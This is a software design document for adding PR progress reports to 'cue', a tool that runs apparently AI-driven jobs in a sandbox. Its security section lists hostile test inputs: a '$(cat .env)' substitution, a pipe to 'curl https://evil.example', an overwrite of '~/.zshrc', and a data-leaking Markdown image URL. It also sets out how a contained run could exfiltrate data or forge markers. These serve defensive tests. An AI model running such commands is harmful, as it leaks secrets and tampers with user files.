# Engineering design for CUE-6: Show a run's progress in its PR

This document says how to build the approved UX (`docs/specs/cue-6/ux.md`) in cue's code.
It starts from the task CUE-6 and the plan. The council was go-engineer, security,
operator, and maintainer.

## 1. Summary

A run reports progress with a new report verb, `cue report progress <item> [--step]
"<text>"`. The shim cleans and cuts the text and writes it to the journal. The daemon
stores it in a new `progress` table, and calls a new gate hook, `progress`, at most once a
minute per item, and at once when the item's status changes. The dev-cue gates implement
the hook: the first call opens the draft PR, and later calls edit the body and post one
comment per step. The `ended` hook writes the final body and marks the PR ready; the run
gets no token and no network, and the gate stays the only code that writes to GitHub.

## 2. Design

### Decision: a report verb and a gate hook, not `policy.egress`

All four personas chose the preferred design of the task. The reasons:

- **The guard cannot keep a run to its own PR.** The guard limits `gh` to a repository,
  not to a PR (`internal/guard/bash.go:229-280`). With `gh pr edit`, a run could edit,
  close, or mark ready any PR in the repository.
- **The token would reach the run's child process.** `cue exec` puts the token in the
  environment of the command that it starts (`internal/cli/inrun.go:149-157`).
- **cue could not limit or log the writes.** With the hook, the daemon owns the rate
  limit, the caps, the log rows, and the drop after `ended`.
- **One place writes to GitHub.** The rule that the gate does every write to GitHub
  (`docs/design.md:1034-1035`) stays true. Otherwise every skill owns its own GitHub calls.

### `internal/protocol`

`Request` and `Entry` each get `Step bool`. The CLI sends `--step` to the shim in the
request, and the shim writes it to the journal in the entry.

### `internal/cli`: the verb

- `cmdReport` (`internal/cli/inrun.go:72-114`) gets the case `progress`. It parses
  `progress <item> [--step] <text...>`. `--step` may come before or after the item.
- An empty text is an error: `cue report progress needs an item and a text`, exit 1.
- When `protocol.Call` fails (`inrun.go:104-108`), `progress` prints `cue report progress:
  not sent (<error>). Go on with the work.` and exits 0. The other verbs keep "Stop
  working on this item", because they have side effects; `progress` does not.
- The usage line (`inrun.go:79`) becomes one verb per line, as the UX document shows.
- Output: `ok`, then the `gone:` lines, as for the other verbs (`inrun.go:109-112`).

### `internal/shim`: the check, the text, and the journal

- `handleReport` (`internal/shim/shim.go:193`) gets its own `progress` case in the verb
  switch (`:209`). It uses the check that the item is in this run (`shim.go:213-216`). A
  run can name only an item; it can never name a PR.
- **The text.** The shim applies `store.Clean` (`internal/store/runs.go:385`), which
  removes control characters such as `\x1b[31m`. It replaces each newline and tab with a
  space. Then a new function, `head`, keeps the first 200 characters, never splits a rune,
  and adds `…` when it cuts. `clip` (`shim.go:621-626`) does not fit: it keeps the last
  bytes, can split a rune, and adds no `…`.
- It writes one `EReport` entry with `Verb: "progress"`, the item, the text, and `Step`.
- **A cap per run.** The shim counts the progress entries of the run. At 500 it writes one
  last entry with an empty text, which the daemon logs as `dropped: over 500 progress
  reports in this run`. After that it answers `ok` and writes nothing. The journal has no
  cap today, and a looping skill must not fill the disk.

### `internal/daemon`: apply, queue, and call

**Apply.** `daemon.apply` (`internal/daemon/runs.go:649-662`) applies each journal entry
once, by `journal_seq`. For `progress` it calls a new `store.AddProgress`, not
`ReportItem`, so the item state machine does not change. The text is in the journal on
disk before the daemon reads it, so a restart loses nothing.

**Queue.** Progress does not use the `items.hook` column. That column holds one hook,
`NextHook` skips `in_flight` and `started` items (`internal/store/hooks.go:18-19`), and
every write to it bumps `hook_seq` through the trigger at `internal/store/store.go:168-170`.
A progress write there would make a running `prepare` or `ended` lose its
compare-and-swap. Progress has its own table (section 3).

**Which jobs `runHooks` visits.** Today `runHooks` (`internal/daemon/hooks.go:35-79`)
visits only the jobs of `PendingHookJobs` (`internal/store/hooks.go:29-30`), which need
`items.hook != ''`. A running item has an empty `hook`. So `PendingHookJobs` becomes the
union of those jobs and the jobs with a due progress row (`pending`, and
`progress_next_at <= now`). When `NextHook` finds
nothing for a job (`hooks.go:61-65`), `runHooks` then asks `NextProgress`.

**When an item is due.** `NextProgress(job)` returns the item whose oldest pending row is
the oldest, so one busy item cannot hold the slot. An item is due when all of these are
true:

- the gate declares the hook `progress` (a new bit, `HookProgress`, in `gateHooks`,
  `hooks.go:20-29`);
- the item has a `pending` row;
- the item's `hook` is not `ended`, and `ended_gen < gen`;
- no `prepare` hook of the item is pending;
- `items.progress_next_at <= now`.

**The rate.** After a call, `progress_next_at` is now + 60 seconds. A new status row sets
it to now, so a question or a failure reaches the PR at once. A body update in between is
combined with the next one.

**Paused and held jobs.** Progress runs for them too. Their runs go on working, and a
progress call starts no run.

**The slot.** `runHooks` keeps one hook at a time for each job. It asks `NextHook` first,
so `prepare` and `ended` always go before progress. The progress hook has its own timeout
of 60 seconds, not `hook_timeout` (default 10 minutes, `internal/job/job.go:270`). So a slow
GitHub call delays another item's `ended` by at most a minute. The council chose one slot
over a second lane per job: a second lane would run `progress` and `ended` for one item at
the same time, and both push to the same branch.

**Coalescing.** One call sends the newest body state and the unsent steps. Older pending
body rows become `dropped`, and the daemon writes one `gate_checks` row `combined` for
them. Steps are never combined: each one posts its own comment.

**The step cap.** The daemon sends at most 12 step rows per item, over all attempts and
generations. It counts the `sent` step rows in `progress`. It marks a step over the cap
`dropped` and writes a `gate_checks` row `limited: over 12 step comments`. The body is
still updated. Comments for waiting, unsure, stuck, and closed are not steps and do not
count.

**Results.** `runProgress`, a new function next to `runHook` (`hooks.go:82`), marks the
sent rows `sent`, sets `items.pr_at`, and stores the reply's `link` in `items.pr_link`. On
a failure, the rows stay `pending`, `items.progress_fails` goes up by one, and
`progress_next_at` backs off: 1, 2, 4, then 8 minutes. After 5 failures in a row
(`MaxEndedTries`, `internal/store/hooks.go:12`), cue marks the item's pending rows
`dropped`, logs `gave up`, and calls `d.notify` once, as a failed `prepare` does
(`internal/daemon/hooks.go:156`). A call that works, or a new status row, sets the count
to 0. So a `waiting` item that waits for days makes no calls after the fifth failure. A
failed progress hook never counts as an attempt, never sets
`EndedFailed` (`internal/store/items.go:708-713`), and never makes an inbox row. Each call
writes one `gate_checks` row with `hook = 'progress'` (`hooks.go:89`): `sent`, `combined`,
`limited`, `failed` with its reason, or `dropped`. So `cue logs item:<id>` shows the rows
of the UX mock-up L3, with no new log table.

**Status changes.** A new SQLite trigger adds a status row to `progress` when an item with
a folder, the bit `HookProgress`, and `ended_gen < gen` changes to `started`, `waiting`,
`unsure`, `stuck`, or to `ready` from `in_flight` or `started` (a failed attempt). It adds a
row other than `started` only when the generation already has a `started` row. An item
that never started gets no draft: a cancel or a harness failure sends an `in_flight` item
back to `ready` (`internal/store/items.go:604`), a lost run makes it `unsure`
(`items.go:580`), and a run can report `failed` before `started` (`items.go:517-522`).
An item of a gate without the hook gets no rows, so triage, spec-draft, and old gates
leave nothing pending. `stuck` is needed: a run that
uses up its attempts goes through `setReadyOrStuck` (`internal/store/items.go:522`) and
gets no `ended` hook (`internal/store/hooks_test.go:113`). `ended` runs for `done`, `gone`,
and `dismissed`, with its reason (`docs/design.md:359`).

**After `ended`.** `NextProgress` skips an item whose `hook` is `ended` or whose
`ended_gen >= gen`. `EndedDone` (`internal/store/hooks.go:121`) marks the generation's
pending rows `dropped`. This covers every path that sets `hook = 'ended'`: the
`items_ended` trigger, a reopen (`items.go:241`, `:723`), `PrepareFailed`, and
`StuckForTypes` (`hooks.go:77`, `:91`). The design adds no change to `items_ended`: every
trigger uses `CREATE TRIGGER IF NOT EXISTS` (`store.go:168`, `:174`), so an existing store
would keep the old body. A report that arrives after `ended` is stored as `dropped` at
once.

**A closed PR.** The gate checks the PR before each write. When a person closed it, the
hook's reply lists the item's source ID in `gone`. `runProgress` checks the reply with
`CheckProgressReply`, then calls a new `store.MarkGoneByID(item)`. It applies the same rule
as a gone report from `check` (`docs/design.md:128`), for this one item only. Then it calls
`refreshInputs` (`internal/daemon/runs.go:251`), so the shim answers `gone:` to the run's
next `cue report` (`internal/shim/shim.go:231`), and the skill stops. See Open question 2
for the status that the item ends in.

### `internal/gate`: the protocol

- `progress` goes into `hooksReady` (`internal/gate/v2.go:310`) and into the switch of
  `ParseTypes` that refuses unknown hooks (`v2.go:332-334`). The kit's `HOOKS`
  (`internal/gate/kit/gate.ts:287`) gets it too.
- `Request` (`v2.go:61`) gets these fields, set only for the hook `progress`:

  ```json
  { "version": 2, "hook": "progress", "job": "council-ux", "vars": {}, "env": {},
    "item": { "id": "i7m2q", "data": {}, "prepared": {}, "status": "started" },
    "dir": "/…/items/council-ux/i7m2q-1", "attempt": 1, "max_attempts": 3,
    "run": "r4k9x",
    "progress": {
      "text": "Round 2 of 2: 1 of 4 reviews written", "at": "2026-11-06T14:31:15Z",
      "steps": [ { "seq": 4, "text": "Round 1 of 2 done: 2 of 4 approve", "at": "…" } ],
      "question": "", "reason": "", "next_at": "" } }
  ```

  `question` is set for `waiting`, `reason` for a failed attempt or `stuck`, and `next_at`
  for `ready` after a failure. `item.pr_link` is the stored `link`, or `""`. The gate
  builds every state of the UX state table from this one request.
- `Reply` gets one optional field, `link`: the PR's URL. `gone` is the existing field.
- **A new validator, `CheckProgressReply`**, next to `CheckPrepared`. `CheckReply`
  (`v2.go:424-460`) checks a `check` reply, and its `gone` list reaches the store through
  `CommitGate2`, which marks any named item gone (`internal/daemon/runs.go:178-180`). A
  progress reply never takes that path. `CheckProgressReply` refuses `items` and `cursor`;
  it allows `gone` only empty or exactly the request item's source ID; and it requires
  that `link` starts with `https://`, is at most 300 bytes, and is clean after
  `store.Clean`.
- `ended` gets the same `run`, `attempt`, `max_attempts`, and `item.pr_link`, so its
  closing comment has the footer of the UX mock-ups, and it writes to the PR that the
  progress hook opened.
- A new generation starts with an empty `pr_link`, so a reopen after a closed PR opens a
  new draft, as the UX document says. A retry in the same generation keeps it.

### `internal/store`

- The `progress` table and the status trigger (section 3).
- `AddProgress`, `NextProgress`, `ProgressSent`, `ProgressFailed`, `MarkGoneByID`, and
  `LatestProgress` for the TUI and the CLI.
- `PendingHookJobs` also lists jobs with pending progress rows. `EndedDone` drops the
  generation's pending rows.
- `items.pr_link`, `items.pr_at`, and `items.progress_next_at`, through `columns`
  (`internal/store/store.go:142`).
- `PruneEnded` (`internal/store/items.go:674`) also deletes the item's `progress` rows,
  and its `gate_checks` rows with `hook = 'progress'`. `gate_checks` is not pruned today.

### `internal/tui` and the CLI

- `runDock` (`internal/tui/runs.go:175-188`) shows the progress line after the question
  and the reason, and before the summary, as the UX document says. It adds the PR line
  when the item has `pr_link`: `PR #<n> draft · updated <age>`, and the failure or the
  limit from the last progress `gate_checks` row.
- `cue show item:<id>` adds the lines `progress` and `pr` after `run`.
- `cue logs item:<id>` shows the progress rows with no change to its code, because they
  are `gate_checks` rows.

### `contrib/dev-cue`: the gates

All GitHub writes stay in `contrib/dev-cue/lib.ts`, next to `openPr` (`lib.ts:234-243`).

**One body function.** `progressBody(state)` and `prBody` (`lib.ts:164-169`) share the
footer and live side by side. The progress hook and `ended` call only these two, so the
bodies cannot drift.

**The PR comes from cue, never from the run.** The gate derives the branch from the
item's data: `cue/<task>-<stage>` for a council, `cue/<task>-build` for a build. The first
progress call opens the draft and returns its URL as `link`; cue stores it in `pr_link` and
sends it in every later request. Before each write, the gate reads that PR and requires
all of these:

- it is open;
- `head.ref` is the branch, and `head.repo.full_name` is `vars.repo`, so a fork PR with the
  same branch name never passes.

When the PR of `pr_link` is closed, the progress hook replies `gone` and writes nothing,
and `ended` writes nothing. The gate never opens a second PR for one generation. Without
this rule, `openPr` would open a new PR at once, because it searches only open PRs
(`lib.ts:235-239`) and the branch still exists.

**The draft opens in the first progress hook, not in `prepare`.** The status row
`started` makes the first call due at once, so the draft opens within a minute of
`started`. When `pr_link` is empty:

1. When the branch does not exist, the gate makes a clone in `<dir>/commit`, as
   `commitAndOpenPr` does (`lib.ts:125-128`), and writes a placeholder that the gate
   makes, never a file of the run. For a council: `docs/specs/<task>/<stage>.md` with the
   text "The council writes this document. See the PR body." For a build: the task's
   status change, as `ended` makes it (`build.gate.ts:328-331`). It pushes with
   `--force-with-lease=refs/heads/<branch>:`, so the push works only when the branch does
   not exist, as the fix push at `build.gate.ts:339` uses a lease.
2. When the branch exists, the gate pushes nothing. A person's commits on it, or an
   earlier generation's branch, stay.
3. It calls `openPr` with a new field `draft: true` (`openPr` has none today,
   `lib.ts:234`), and returns the PR URL as `link`. When `openPr` finds an open PR on HTTP
   422, the gate uses it only when its head repository is `vars.repo`.

A later call finds the PR and does not push. The hook reads nothing in `<dir>/out/`: the
text comes from the request.

**What the progress hook writes.**

- The body: `progressBody`, for the status and texts in the request (UX mock-ups B1 to B4).
  One `PATCH /pulls/<n>`.
- One comment per step in the request (mock-up C1), and one comment when the status is
  `waiting`, `unsure`, or `stuck` (mock-up C2).
- Each comment ends with a hidden marker that the gate writes, `<!-- cue:<item>:<gen>:<seq>
  -->`. Before it posts, the gate reads the PR's comments and skips a step whose marker is
  already there. It accepts a marker only as the last line of a comment whose author is
  the author of the PR in `pr_link`, that is, the token's user that opened the draft. A
  run's text cannot
  forge it: the text is in a code span, never on the last line, and the marker check
  never stops a step over the cap, because the daemon enforces the cap. The marker only
  stops a second post after a restart (`docs/design.md:384`).

**What `ended` does now.** Today `ended` returns unless the reason is `done`
(`council.gate.ts:93`, `build.gate.ts:298`). It now acts on these reasons when the item's
PR exists:

| Reason | What `ended` does |
|---|---|
| `done` | As today, plus: `PATCH` the body to `prBody` (today `openPr` does not change the body of a PR that it finds), then mark the PR ready. When the PR is closed, write nothing, and log it. |
| `gone`, `dismissed` | One closing comment (mock-up C3), then close the PR. The gate picks the C3 text from the reason and the PR's state. |
| `stuck` | Only after a failed `prepare`, so no draft exists. Nothing. |
| `reopened` | Nothing. The next generation reuses the PR. |

**`ended` no longer force-pushes over other commits.** Today `ended` rebuilds the branch
from base and pushes with `--force` (`lib.ts:128`, `:144`; `build.gate.ts:339`). Before
this design nobody saw the branch before `ended`. Now the draft is open for the whole run,
so a person can push to it. Two rules:

1. The B1 body says "Do not push to this branch. cue replaces it when the run is done."
2. Before it pushes, `ended` reads the branch head and lists the commits in
   `base..head`. When one has an author other than `cue <cue@localhost>` (the identity of
   `lib.ts:143`), `ended` pushes nothing and fails with "the branch has commits that cue
   did not make: <sha>". The item gets the `ended` inbox row, as today. Otherwise it
   pushes with `--force-with-lease=refs/heads/<branch>:<head>`, on the head that it read.

GitHub's REST API cannot mark a draft ready. `ended` uses the GraphQL mutation
`markPullRequestReadyForReview`, through a new `githubGraphql` function in `lib.ts`. This
comes from the personas' knowledge of the API; the spec checks it.

**A secret scan of the summary and the document.** With this design, `ended` writes the
run's `summary.md` into the body of an existing PR (`readSummary`, `lib.ts:155-157`), and
the council's `doc.md` goes to the branch. Neither is scanned today; only the build's diff
is (`build.gate.ts:145`). Move `SECRETS` (`build.gate.ts:36`) to `lib.ts`. `ended` scans
`summary.md` and `doc.md` with it. On a match it writes no body and pushes no document,
and fails with "refused: out/summary.md has a line that looks like a secret", without the
line.

**The build's own check.** The build gate's `check` makes a fix item for each open
`cue/*-build` PR whose CI failed (`build.gate.ts:218-245`). The draft would make it fix the
placeholder. `check` now skips draft PRs (`pr.draft`).

**Fix and ask items.** A build item of kind `fix` or `ask` has a PR that is already ready.
The progress hook does nothing for them: it returns no `link`, and `ended` keeps today's
behaviour. The UX document puts a CI fix after `ended` out of scope.

**Triage and spec-draft** do not declare the hook. Their PR opens at the end, as today.

### The text that reaches GitHub

The run's texts (progress, steps, the question, the reason) go to GitHub with the token,
outside the sandbox. One function in `lib.ts`, `safeText`, handles them. The progress hook
and `ended` call it for every run text:

1. `cleanText` (`lib.ts:64`) on one line, at most 200 characters.
2. **A secret scan** with `SECRETS`. A text that matches is not sent. The hook logs
   "refused: the text looks like a secret", without the text.
3. **Markdown is made harmless.** The text goes into an inline code span, with each
   backtick replaced by `'`. In a code span GitHub renders no mention (`@user`,
   `@org/team`), no issue reference (`#123`), no link, no image, and no HTML. This matters
   most for images: GitHub's image proxy fetches the URL of `![](https://…/?d=<data>)`,
   so a run with no network could send data out through a PR body.

The council chose the code span over escaping each character, because one rule covers
every case and a test can prove it. The UX mock-ups show plain text; the code span changes
only the look.

A refused text still answers `ok` to the run, so a run cannot probe the filter.

**A closed draft and the UX text.** The UX document's B1 says "Closing this PR stops the
run and dismisses the item in cue", and C3 says "cue dismissed item i7m2q"
(`ux.md:246`, `:342`). This design stops the run, but the item becomes `unsure`, marked
gone, not `dismissed` (Open question 2). So `progressBody` says "Closing this PR stops the
run.", and the C3 text says "This PR was closed, so cue stopped the run. Dismiss item
i7m2q in cue." until the reviewer decides otherwise.

### Skills

- `dev-council` (`contrib/dev-cue/skills/dev-council/SKILL.md`): after `started`, report
  `Round 1 of <n>: writing positions`. After each persona file, report the count. At the
  end of each round, report `--step` with the verdicts and the first open question. The
  texts are as in the UX document's table "What the skills report".
- `build` (`contrib/dev-cue/skills/build/SKILL.md`): report `--step` at the end of each
  step that the skill names, such as "Code written, tests pass".
- Both skills: "A progress report that fails does not stop the work."

### Docs

In the same PR as the code:

- `docs/design.md`: the hooks table (`:353-357`), the envelope (`:346-349`), Store
  (`:809`), Report API (`:876-893`), and the dev-cue section (`:1034-1053`).
- `README.md`: the hook list and the report examples.
- `contrib/dev-cue/README.md:71`: "`ended` does every write, and only when the item is
  done" is no longer true.
- `docs/specs/cue-6/ux.md:101-104`, `:246`, and `:342`: they say that closing the draft
  dismisses the item. They change to the text of this design, or to the reviewer's answer
  to Open question 2.

## 3. Data and state

### The `progress` table

```sql
CREATE TABLE IF NOT EXISTS progress (
  item   TEXT    NOT NULL,                   -- items.id
  gen    INTEGER NOT NULL,
  seq    INTEGER NOT NULL,                   -- per item, increasing
  kind   TEXT    NOT NULL,                   -- body | step | status
  text   TEXT    NOT NULL DEFAULT '',
  status TEXT    NOT NULL DEFAULT '',        -- for kind = status
  run    TEXT    NOT NULL DEFAULT '',
  at     INTEGER NOT NULL,
  state  TEXT    NOT NULL DEFAULT 'pending', -- pending | sent | dropped
  PRIMARY KEY (item, seq)
);
```

Three row states are enough. A row is `pending` until a call sends it or cue drops it. The
reason for a failure, a limit, or a combine is in the `gate_checks` row, not in the
`progress` row.

`items` gets `pr_link`, `pr_at` (the time of the last update that worked),
`progress_next_at`, and `progress_fails`. They are added through `columns` (`internal/store/store.go:142`), so
an existing store opens as before.

### The trigger

**New, `items_progress_status`**: on an update of `items.status` to `started`, `waiting`,
`unsure`, `stuck`, or to `ready` from `in_flight` or `started`, for an item with a folder,
the bit `HookProgress`, and `ended_gen < gen`, it inserts a `status` row, sets
`progress_next_at` to now, and sets `progress_fails` to 0. A status other than `started`
needs a `started` row in the same generation. It is
a new trigger, so `CREATE TRIGGER IF NOT EXISTS` adds it to an existing store.

### Restart

The journal holds each report until the daemon applies it, by `journal_seq`. The
`progress` table holds what is unsent. After a restart, `runHooks` finds the due rows as
before. A progress hook that the restart cut off runs again: the body edit is the same,
and the comment marker stops a second comment.

## 4. Security

### What is new

- **A run** can make cue write to GitHub, but only through the hook, only to the PR of its
  own item, only as a one-line text of 200 characters, at most once a minute, plus one
  comment per step, at most 12. The run gets no token, no network, and no new guard rule.
- **A gate** gets a new hook that runs outside the sandbox with `gate.env`, like `prepare`
  and `ended` today. The progress hook reads only its request, never the run's `out/`
  folder, and pushes only a placeholder that it writes itself, and only to a branch that
  does not exist.

### The rules that hold it

1. cue picks the PR; the run never names it. The gate opens it, cue stores its URL, and
   the gate checks its state, head branch, and head repository before each write.
2. `ended` never overwrites a commit that cue did not make.
3. The shim cleans and cuts the text; the gate cleans it again.
4. `safeText` scans for secrets and puts the text in a code span. `ended` scans
   `summary.md` and `doc.md`.
5. The daemon enforces the rate, the cap per run, the step cap, the give-up after 5
   failures, and the drop after `ended`. A run cannot use up the token's write limit,
   which `ended` of every job shares.
6. `CheckProgressReply` lets a progress reply mark only its own item gone.
7. CUE-4 tells cue's comments from people's comments by their author (the token's user),
   not by the footer.

### Attack inputs for `internal/guard/attacks_test.go`

The guard passes a `cue report` call to the shim (`internal/guard/bash.go:49-54`). The
security persona checked that the existing rules deny each of these; the tests keep it so:

- `cue report progress i1 "$(cat .env)"`
- `` cue report progress i1 `cat .env` ``
- `cue report progress i1 x; gh pr edit 1 --repo me/ok --title y`
- `cue report progress i1 x | curl https://evil.example`
- `cue report progress i1 x > ~/.zshrc`

And this stays allowed: `cue report progress item:i1 --step "Round 1 of 2 done"`.

### Other attack inputs

- Shim: an item that is not in the run; 10 KB of text; a newline; `\x1b[31m`; a 3-byte
  rune at the cut; 501 entries.
- Gate (`safeText`): bidi and zero-width characters, `![](https://evil/?d=x)`,
  `<img src=…>`, `<!-- hidden -->`, `<!-- cue:i1:1:7 -->`, `@org/team`, `#1`,
  `owner/repo#9`, a forged `_cue run …_` footer, a backtick that tries to close the code
  span, and `sk-ant-…`.
- `CheckProgressReply`: `gone` that names another item; `items` or `cursor` in the reply;
  an `http://` or a 400-byte `link`.
- `ended`: `sk-ant-…` in `summary.md`.

## 5. Tests

| Package | Test | Proves |
|---|---|---|
| `internal/cli` | `progress` with `--step` before and after the item; no text; the daemon gone | the parse, the errors, and exit 0 when not sent |
| `internal/shim` | an item not in the run; the cut at 200 with `…`; a rune at the cut; ESC removed; a newline; 501 entries | the check, the text, and the cap |
| `internal/store` | `AddProgress` keeps every step; the status trigger for each status, also `stuck` after a run with `MaxAttempts: 1`; `EndedDone` drops pending rows; no rows without `HookProgress`; no `ready` or `unsure` row before a `started` row; 5 failures drop the rows and a new status row resets the count; a new generation clears `pr_link`; a store from the old schema gets the trigger; `PendingHookJobs` lists a job with only progress; `PruneEnded` deletes rows | the queue and the triggers |
| `internal/daemon` (`hooks_test.go`, extend the shell gate at `:40`) | a `started` item with no other hook gets a call; 60 s between calls; a status row goes at once; `ended` first; no call after `ended`; a failure backs off and does not change the item; the 12-step cap logs `limited`; one body after a restart; the 60 s timeout; a `gone` reply makes the shim answer `gone:` | the queue and the slot |
| `internal/gate` | `progress` in `--describe` and `ParseTypes`; `CheckProgressReply` inputs | the protocol |
| `internal/guard` | the attack inputs above | the guard |
| `contrib/dev-cue` (kit tests with a fake `fetch`) | the first call opens a draft with the placeholder; an existing branch is not pushed; a later call only edits; a marker from another author is ignored; a closed `pr_link` gives `gone` and no second PR; a fork PR on the same branch name is refused; `ended` refuses a branch with a commit that cue did not make; `ended` per reason; ready through GraphQL; `check` skips drafts; `safeText` inputs; the summary scan | the gates |
| `internal/tui` (`TestDrive`) | S1 at 80x24, and S3 | the screens |

## 6. Rollout

- **Order.** cue ships first, the gates second. An old cue refuses a new gate, because
  `ParseTypes` refuses a hook that it does not know (`internal/gate/v2.go:332-334`).
- **Kit version.** Bump `KIT` (`internal/gate/kit/gate.ts:12`) and `Version`
  (`internal/gate/kit/kit.go:13`) together; `internal/gate/node_test.go:66` requires them
  to match. Do not bump `MinVersion` (`kit.go:14`): a new cue checks it against every gate
  (`v2.go:321`), so a bump would refuse every existing gate.
- **The dev-cue copy of the kit.** The dev-cue gates run their own copy,
  `contrib/dev-cue/.cue/gate.ts`, which refuses the hook `progress` (`:287`, `:302`).
  Slice 2 refreshes it with `cue gate init`.
- **An old gate on a new cue.** It does not declare `progress`. `cue report progress`
  answers `ok`, cue stores the text for the TUI and `cue show`, and calls nothing.
- **An old skill.** It never reports progress. Nothing changes.
- **Downgrade.** An old daemon's `apply` passes the unknown verb to `ReportItem`, which
  returns `unknown report "progress"` (`internal/store/items.go:530`). `apply` logs it and
  goes on (`internal/daemon/runs.go:660-662`), and `journal_seq` still advances, so the run
  does not fail. The cost is at most 500 log lines per run. An old binary ignores the new
  table and columns.
- **CI.** One more CI run per draft, on the placeholder.
- **Nothing breaks for an existing job file.** No job field changes.

## 7. Alternatives

- **`policy.egress` with `gh pr comment` and `gh pr edit`.** Rejected; see section 2. The
  guard cannot keep a run to one PR, and the token reaches the run's child process.
- **The progress in `items.hook`.** Rejected. It holds one hook, `NextHook` skips running
  items, and its trigger would break the compare-and-swap of `prepare` and `ended`.
- **Open the draft in `prepare`.** The maintainer and the go-engineer proposed it, so that
  the PR number is in `prepared`. Rejected: a failed `prepare` counts as an attempt
  (`internal/store/hooks.go:63-84`), so a GitHub outage would make items stuck, and the
  draft would open while the item waits in the queue. The branch gives the same "own PR
  only" property.
- **A second hook lane per job.** The operator proposed it, so that a slow update cannot
  delay `ended`. Rejected: `progress` and `ended` of one item would push to the same branch
  at the same time. The 60-second timeout bounds the delay.
- **Change `items_ended` to drop the rows.** Rejected: `CREATE TRIGGER IF NOT EXISTS` keeps
  the old body in an existing store, and the trigger does not cover every path to `ended`.
  `EndedDone` and `NextProgress` cover them all.
- **Escape each Markdown character.** Rejected for the code span; see section 2.
- **A file of posted comment keys in the item folder.** The operator proposed it. The
  marker in the comment is the same check, and it also holds when cue crashes between the
  post and the write of the file.
- **Count the 12 steps in the gate, from the markers.** Rejected: the gate sees only the
  comments that it reads, and a comment can carry a marker. The daemon counts its own rows.
- **A limit for all jobs together.** The operator proposed 30 hooks a minute. Not in this
  design: one slot per job and one call a minute per item already bound it. See Open
  question 3.

## 8. Slices

1. **cue core.** The verb, the shim, the `progress` table and trigger, the hook in the
   protocol and `CheckProgressReply`, the daemon queue, the TUI and CLI lines, the guard
   tests, and the docs. Test it with the shell gate in `hooks_test.go`. Nothing in dev-cue
   changes.
2. **dev-cue.** `safeText`, `SECRETS` in `lib.ts` and the summary scan, `progressBody`, the
   draft in the first progress hook, `ended` per reason, ready through GraphQL, `check`
   skips drafts, and the skill changes.

## 9. Open questions

1. **Is the text in a code span acceptable to read?** Suggestion: yes. It is the one rule
   that makes every mention, link, and image harmless.
2. **What status does an item get when a person closes its draft?** Today a gone report
   for a `started` item makes it `unsure` at run end, marked gone (`docs/design.md:128`).
   The UX document wants it dismissed. Suggestion: use the existing path in this task. The
   run stops, and the person dismisses the unsure row with one key. The PR text says so. A
   change to the state machine is its own task.
3. **Is a limit for all jobs together needed?** All jobs share one token. Suggestion: not
   now. Add it when `cue logs` shows GitHub limits.
